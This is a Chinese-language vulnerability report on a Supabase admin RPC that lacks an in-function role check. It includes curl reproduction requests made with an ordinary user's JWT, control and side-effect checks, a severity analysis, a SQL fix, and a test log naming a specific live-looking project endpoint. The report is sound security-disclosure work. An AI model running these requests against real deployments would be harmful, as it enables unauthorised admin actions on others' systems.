# Supabase RPC referral_finalize_due 缺少函数内角色校验（任意 authenticated 用户越权触发管理端结算准备）

## 原理
`public.referral_finalize_due()` 是 SECURITY DEFINER、零参数的管理端 RPC（前端 admin Referral desk 调用，
成功提示 "N closed week(s) prepared for review"，无到期周提示 "No new closed weeks to prepare"）。
EXECUTE 权限授予了 `authenticated` 角色（anon 无 EXECUTE → 401 42501），但函数体内没有像其它 `admin_*`
RPC 那样校验调用者角色（对照函数 `admin_list_referrals` 会抛 P0001 Not authorised）。因此任何自注册
普通用户都能越权执行管理员的"到期推荐周结算准备"动作（结算时点可能被非管理员操纵）。

## 前置条件
1. 目标前端硬编码的 Supabase publishable key（sb_publishable_ 前缀，公开设计）：从 `https://<TARGET>/assets/*.js`
   grep `sb_publishable_|SUPABASE_URL` 获得（本靶在 /assets/ui-bits-*.js 内明文）。
2. 任意一个自注册并完成邮箱验证的普通 authenticated 用户 JWT（非管理员），经
   `POST /auth/v1/token?grant_type=password` 或 `grant_type=refresh_token` 获取。
3. 产生真实业务写入需库中已存在"到期未结算推荐周"（由业务运营产生）；本靶已确认普通用户对配置类表
   INSERT 被 RLS 拒绝（42501），无法自造到期周来激活写入 → 条件性越权。

## 复现（三对照判定法）
```bash
P='https://<proj-ref>.supabase.co/rest/v1/rpc'
K='<publishable_key>'
JWT='<普通用户JWT>'

# ① 主判定：普通用户 JWT 调用管理端 RPC → 200 + 标量计数（如 "0"）
curl -s -w '\nHTTP %{http_code}' -X POST "$P/referral_finalize_due" \
  -H "apikey: $K" -H "Authorization: Bearer $JWT" \
  -H 'Content-Type: application/json' --data '{}'
# → HTTP 200, body "0"（非管理员却执行成功 = 函数级鉴权缺失；幂等可重复）

# ② 阳性对照（证明该 JWT 确非管理员、服务端鉴权机制存在）：同一 JWT 打真正有校验的 admin RPC
curl -s -w '\nHTTP %{http_code}' -X POST "$P/admin_list_referrals" \
  -H "apikey: $K" -H "Authorization: Bearer $JWT" \
  -H 'Content-Type: application/json' --data '{}'
# → HTTP 400 {"code":"P0001","message":"Not authorised"}

# ③ 匿名对照（证明 EXECUTE 仅授予 authenticated，非公开授权）
curl -s -w '\nHTTP %{http_code}' -X POST "$P/referral_finalize_due" \
  -H "apikey: $K" -H 'Content-Type: application/json' --data '{}'
# → HTTP 401 {"code":"42501","message":"permission denied for function referral_finalize_due"}

# ④ 副作用基线（Prefer: count=planned，调用前后各一次，确认是否触发真实写入）
for t in referral_weeks referral_winners ledger_entries; do
  curl -s -o /dev/null -D - "https://<proj-ref>.supabase.co/rest/v1/$t?select=*&limit=0" \
    -H "apikey: $K" -H "Authorization: Bearer $JWT" \
    -H 'Prefer: count=planned' | grep -i content-range
done
# 基线无变化 → 当前无到期周，零数据写入，属条件性越权（业务完整性风险）
```

## 判据
- ① 返回 200（非 42501/P0001），且 ② 同一 JWT 被 P0001 拦截、③ 匿名被 42501 拒绝 → 函数内缺角色校验成立。
- 若 ① 返回 N>0 且 ④ 三表行数变化 → 越权写入实际可触发，严重度应升级（非管理员可代管理员提前结算送审）。
- 函数签名核验：`GET /rest/v1/`（带 apikey）返回的 OpenAPI 中 `/rpc/referral_finalize_due` 仅 POST、
  args 为无 properties 的 object（零参数）。

## 失败时的常见原因
- 401 42501：JWT 无效/过期；或目标已 `revoke execute ... from authenticated`（已修复）。
- 400 P0001 Not authorised：目标已补函数内角色校验（已修复）。
- 前端确认语义：admin 前端 `u.rpc('referral_finalize_due')` 无参调用，成功 toast
  `${e} closed week(s) prepared for review`，否则 `No new closed weeks to prepare`。

## 利用面边界（本靶判定，为何只定 medium）
- 返回值仅为标量计数 N，无 setof/table 返回结构，不构成数据读取通道 → 不能用于拖库
  （SECURITY DEFINER 只改变函数内部执行身份，不改变返回给调用者的内容）。
- 不产生凭据、不改变调用者角色、不返回管理数据；本靶 17 个 `admin_*` RPC 全部有内部鉴权、
  配置表 INSERT 全 42501，叠加不出提权链。
- 零参数、无文件/路径/SQL 拼接面，无 WebShell/会话/隧道落地原语。
- 定性：真实的函数级鉴权缺失，条件性越权 / 业务完整性风险。

## 证伪条件（出现任一现象则"无实际影响"判定作废，漏洞升级）
- 调用返回 N>0 且 referral_weeks / referral_winners / ledger_entries 行数真实变化；
- 该函数或同库其它 SECURITY DEFINER 函数被发现可返回数据行；
- 普通用户找到自行写入到期周记录的路径（激活条件自造成功）。

## 修复建议
函数体开头校验调用者角色（与 admin_* 对齐），或收回 authenticated 的 EXECUTE：
```sql
create or replace function public.referral_finalize_due()
returns integer language plpgsql security definer
set search_path = public as $$
begin
  if not public.has_role(auth.uid(), 'admin') then
    raise exception 'Not authorised' using errcode = 'P0001';
  end if;
  ...
end $$;
-- 或：revoke execute on function public.referral_finalize_due() from authenticated;
```

## 本靶实测记录（2026-11-06，复现参数留档）
入口 `https://dqxpvtvtxpjhqjbvjyhy.supabase.co/rest/v1/rpc/referral_finalize_due`（网关等价入口
`https://c--89cce902-94dd-41a2-b501-a3210d79004d-prod.lovable.cloud/rest/v1/rpc/referral_finalize_due`
双入口均 200/"0"）：自注册普通用户（user_id f6453d86-3842-4c59-850c-f08bd8872cd7，非 admin）JWT →
① 200 "0" 连续两次幂等；② admin_list_referrals → 400 P0001；③ 匿名 → 401 42501；
④ 基线 referral_weeks */470、referral_winners */108、ledger_entries */6 调用前后一致。